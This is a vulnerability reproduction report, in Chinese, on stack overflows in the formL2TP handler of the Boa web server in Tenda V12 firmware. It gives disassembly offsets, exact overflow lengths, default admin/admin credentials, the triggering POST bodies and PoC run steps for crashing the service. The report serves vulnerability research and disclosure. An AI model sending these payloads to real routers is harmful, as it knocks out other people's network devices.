# VULN-v12-bof3-forml2tp —— Tenda V12 V56.1.1.11 `/boaform/formL2TP` `username`/`password`/`tunnel_secret` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；
  MIPS32 大端 / uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（内存破坏线），此前静态扫描已在 `formL2TP` 中定位到
  同一「add L2TP entry」分支里除 `server` 外的 3 个无界 `strcpy` sink（`server` 已在
  `VULN-v12-bof-forml2tp` 交付）；本报告是这 3 个 sink 的独立复现。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formL2TP`
  （boa `0x43bce4`，URL `/boaform/formL2TP`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formL2TP` 发
  `application/x-www-form-urlencoded` POST，`addL2TP=1`、`server=<短串>`，并带以下任一：
  - `username=<≥314 字节>`（sink `0x43c194` → `$fp+0x43e`）
  - `password=<≥283 字节>`（sink `0x43c1e4` → `$fp+0x45d`）
  - `tunnel_auth=<非空>` + `tunnel_secret=<≥347 字节>`（sink `0x43c0ac` → `$fp+0x41d`）
- 可观察现象（对照 → 触发，fresh 容器每次单发）：
  - 对照 1：`username=313` 字节 → `HTTP/1.0 200 OK`，`GET /admin/login.asp` → 200，Boa 存活
  - 对照 2：`password=282` 字节 → `HTTP/1.0 200 OK`，Boa 存活
  - 对照 3：`tunnel_auth=1` + `tunnel_secret=346` 字节 → `HTTP/1.0 200 OK`，Boa 存活
  - 触发：`username=314` 字节 → **请求没有任何响应字节，TCP 连接被对端关闭**；随后 3 次
    `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
  - 隔离实测的另外两条边界：`password` 282 存活 / 283 崩溃；`tunnel_secret` 346 存活 / 347 崩溃
- 证据（本目录）：
  - `evidence/VULN-v12-bof3-forml2tp.pcap` —— 127 帧真实抓包（41,824 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-bof3-forml2tp.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80 与管理员会话（`boa.conf` 的
  `Auth /boaform/admin /var/boaUser.passwd` 把未登录请求 302 到 `/admin/login.asp`，handler
  不执行）。登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→
  `301 easySet.html`；Boa 按**源 IP** 记授权，不设 cookie。默认凭据 `admin`/`admin` 来自
  `/etc/config_default.xml` 的 `SUSER_NAME`/`SUSER_PASSWORD`。
- 门控与顺序（按反汇编）：
  - `addL2TP` 非空才进入「添加」分支（0x43bebc `lbu; beqz -> 0x43c678`）；该分支内先做
    `strcpy($fp+0x3a4, server)`（0x43bf10，已单列 `VULN-v12-bof-forml2tp`），随后顺序执行
    `tunnel_secret` / `username` / `password` 三个 `strcpy`。
  - `tunnel_secret` 的 `strcpy` 受 `tunnel_auth` 非空控制：0x43c04c `beqz` 后 0x43c054 置
    `0x41c($fp)=1`，0x43c05c `lbu 0x41c($fp); beqz -> 0x43c0b8` 跳过；其余两个无条件。
  - 「`server` 重复」检查在三个 `strcpy` **之前**：重复 `server` 时返回错误页
    "l2tp vpn interface has already exist!"，不会到达 sink。因此 PoC 的每个请求用不同的
    `server`（10.0.0.1..10.0.0.4）。
  - L2TP 表满（2 条）检查在三个 `strcpy` **之后**：第 3 个请求起返回 `Error! Table Full.`
    页（HTTP 200），但 copy 已经执行——实测表满时发 `tunnel_secret=347` 仍会崩溃、
    `username=314` 仍会崩溃（见 §5.3）。PoC 里第 3 个对照（`tunnel_secret=346`）因此在表满状态
    返回错误页，但仍执行到了 sink。
- 证据强度边界（如实）：
  - 证明的是**内存破坏 → 进程崩溃（DoS）**：长度等于边界值时 `strcpy` 的 NUL 落在 saved `$fp`
    （`$fp+0x578`），函数 `lw $fp, 0x578($sp)` 恢复出被破坏的帧指针，返回后进程崩溃。
  - 未构造可控 `$ra`（saved `$ra` 在 `$fp+0x57c`，比 saved `$fp` 再远 4 字节）。不声称 RCE 或
    控制流劫持。
  - 崩溃后容器**不会**自动拉起 Boa（entry.sh supervisor 的 grep 自匹配 bug，见 §3 差异 3），
    复跑需 `docker restart`。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像 tag 按脱敏约定不在交付件中出现；`docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项。本 handler 的 L2TP 链表（`mib_chain`）初始为空——
     即本 PoC 是「默认空表」状态下的首条/次条添加，无需任何 scaffold。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活 `ps | grep 'qemu-mips-static /bin/boa'`
     会匹配到 grep 自身命令行，`grep -q` 恒为 0。复跑前必须 `docker restart`。
  4. `docker restart` 之后 `-P` 的宿主端口可能变化，重启后必须重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 起新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200

# 1) 单独跑 PoC（自带基线 + 3 个对照 + 触发；末态容器内 Boa 已死）
REPRO_NONCE=RV-local-0000000000000004 \
  python3 poc/vuln-v12-bof3-forml2tp.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-bof3-forml2tp \
     --port "$PORT" --iface lo0 --max-secs 14
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-bof3-forml2tp.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-bof3-forml2tp --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-bof3-forml2tp evidence/VULN-v12-bof3-forml2tp.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-bof3-forml2tp

# 3) 重启容器、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-bof3-forml2tp.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-bof3-forml2tp --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-bof3-forml2tp.pcap`，127 帧，41,824 字节，sha256
  `6d64a56d7290573062466a9b510f1bc3764c3c8c0ca0ea4f1ea60cb38d16c1bb`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56927`，
  2026-12-19T05:15:41Z → 2026-12-19T05:15:46Z，tag `VULN-v12-bof3-forml2tp`
- 本次运行 nonce：`RV-2c9e72784be1e3321bc9eb07`（`MANIFEST.json` 的 `nonce` 字段）。
  PCAP 原始字节里在 12 帧出现（帧 5,17,29,41,53,65,77,89,101,111,118,125）：
  `tshark -r evidence/VULN-v12-bof3-forml2tp.pcap -Y 'tcp contains "RV-2c9e72784be1e3321bc9eb07"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code -e http.content_length`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin`（CL 97） | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formL2TP`（CL 348，`server=10.0.0.1`，`username` 313 字节） | 33 | `200`（body 空） | 对照 1：差 1 字节到 saved `$fp`，Boa 存活 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照 1：存活 |
| 53 | `POST /boaform/formL2TP`（CL 317，`server=10.0.0.2`，`password` 282 字节） | 57 | `200`（body 空） | 对照 2：差 1 字节到 saved `$fp` |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 2：存活 |
| 77 | `POST /boaform/formL2TP`（CL 400，`server=10.0.0.3`，`tunnel_auth=1`，`tunnel_secret` 346 字节） | 81 | `200`（`Table Full` 页） | 对照 3：表已满，但 copy 已执行、Boa 存活 |
| 89 | `GET /admin/login.asp` | 93 | `200` | 对照 3：存活 |
| 101 | `POST /boaform/formL2TP`（CL 349，`server=10.0.0.4`，`username` 314 字节） | — | **无响应** | 触发：NUL 落在 saved `$fp`@`$fp+0x578` |
| 111 / 118 / 125 | `GET /admin/login.asp` ×3 | — | **无响应** | 触发后 Boa 已死（3 次连接失败） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formL2TP` @ `0x43bce4`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x43bcf0  addiu $sp, $sp, -0x580        ; frame = 0x580
0x43bcf4  sw    $ra, 0x57c($sp)         ; saved $ra
0x43bcf8  sw    $fp, 0x578($sp)         ; saved $fp
...
; 添加分支（addL2TP 非空）
0x43bf10  jalr  strcpy(fp+0x3a4, server)        ; VULN-v12-bof-forml2tp（已交付）
0x43c034  boaGetVar("tunnel_auth")
0x43c04c  beqz  ; 空 -> 0x43c05c 前的置位被跳过
0x43c054  addiu $t8, $zero, 1
0x43c058  sb    $t8, 0x41c($fp)
0x43c05c  lbu   $t8, 0x41c($fp); 0x43c060 beqz -> 0x43c0b8
0x43c084  boaGetVar("tunnel_secret")
0x43c094  addiu $t8, $fp, 0x39c
0x43c098  addiu $t8, $t8, 0x81          ; dest = fp+0x41d
0x43c0ac  jalr  strcpy(fp+0x41d, tunnel_secret)  ; 无长度检查
...
0x43c16c  boaGetVar("username")
0x43c17c  addiu $t8, $fp, 0x39c
0x43c180  addiu $t8, $t8, 0xa2          ; dest = fp+0x43e
0x43c194  jalr  strcpy(fp+0x43e, username)       ; 无长度检查
...
0x43c1bc  boaGetVar("password")
0x43c1cc  addiu $t8, $fp, 0x39c
0x43c1d0  addiu $t8, $t8, 0xc1          ; dest = fp+0x45d
0x43c1e4  jalr  strcpy(fp+0x45d, password)       ; 无长度检查
```

- 三个目的缓冲区到 saved `$fp`（`$fp+0x578`）的距离：
  `tunnel_secret` 0x578-0x41d = 0x15b = **347**；`username` 0x578-0x43e = 0x13a = **314**；
  `password` 0x578-0x45d = 0x11b = **283**。saved `$ra` 各再远 4 字节。
- 阈值实测与偏移完全吻合（fresh 容器单发二分）：
  `username` 313 存活 / 314 崩溃；`password` 282 存活 / 283 崩溃；
  `tunnel_secret`（带 `tunnel_auth=1`）346 存活 / 347 崩溃。
- 重复 `server` 的检查（"l2tp vpn interface has already exist!"）在这些 `strcpy` 之前；
  L2TP 表满检查（"Error! Table Full."）在其后——实测表满后 `tunnel_secret=347` 仍崩、
  `username=314` 仍崩（§5.3）。

### 5.3 关键响应 / 观测

- 触发帧 101 的 HTTP 请求头包含 `X-Repro-Nonce: RV-2c9e72784be1e3321bc9eb07`，请求体
  `addL2TP=1&server=10.0.0.4&username=` + 314 个 `A`。
- 触发后 TCP 连接被对端关闭且**没有任何响应字节**（PoC 输出 `status=None raw=0`），
  随后 3 次 `GET /admin/login.asp` 全部连接失败（容器内 `ps` 可见 `qemu-mips-static /bin/boa`
  进程消失 —— 运维观测，不属 PoC 证据）。
- 附加实测（不在 PCAP 里，用于说明表满分支）：同一容器先成功添加 2 条（`server=10.0.0.1`,
  `10.0.0.2`），第 3 条起返回 `Error! Table Full.` 页；此时发 `tunnel_secret=347` 仍崩溃、
  发 `username=314` 仍崩溃——证明 copy 在表满检查之前。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 1 | `addL2TP=1&server=10.0.0.1&username=`313 字节 | 200，存活 | 200，`GET /admin/login.asp` 200（帧 29-45） |
| 对照 2 | `addL2TP=1&server=10.0.0.2&password=`282 字节 | 200，存活 | 200，存活（帧 53-69） |
| 对照 3 | `addL2TP=1&server=10.0.0.3&tunnel_auth=1&tunnel_secret=`346 字节 | 200，存活 | 200（Table Full 页），存活（帧 77-93） |
| 触发 | `addL2TP=1&server=10.0.0.4&username=`314 字节 | 崩溃 | 无响应、连接关闭；3 次存活探测全失败（帧 101-125） |

判定：`poc/vuln-v12-bof3-forml2tp.py` 的 7 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP，不声称 RCE。
  saved `$ra` 距三个缓冲区分别 351 / 318 / 287 字节（`$fp+0x57c`）。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- 同一 handler 的 `server` sink 已在 `VULN-v12-bof-forml2tp` 交付，本报告不重复计入。
- 本轮未攻下/未复现的同批静态候选（另见 `coverage-v12bof.md` 覆盖台账）：
  `formIPsec`、`formSetVPN`、`formWlSiteSurvey`；`formIPv6Route`（URL `/boaform/formIPv6Routing`）
  的 `destNet`（0x4b4c60→`$fp+0xac`，219/220）与 `nextHop`（0x4b4f20→`$fp+0xd4`，179/180）在本次
  排查中已由 cmdi1 线交付（`VULN-v12-cmdi1-formipv6route` / `VULN-v12-cmdi1-formipv6route-nexthop`），
  不重复交付。
- 崩溃后 Boa 不会自动拉起（entry.sh supervisor grep 自匹配 bug，§3 差异 3），复跑需人工
  `docker restart`；`repro-verify.sh` 复核用的是重启后的新容器与新端口。
- 没有发现提示注入或可疑指令型内容（固件字符串与响应体均当作数据）。

## 8. 参考

- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`
- 反汇编：`work/rootfs/bin/boa`（Boa/0.93.15，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`），`formL2TP` @ `0x43bce4`
- 同 handler 的首个 sink：`REPORT-VULN-v12-bof-forml2tp.md`
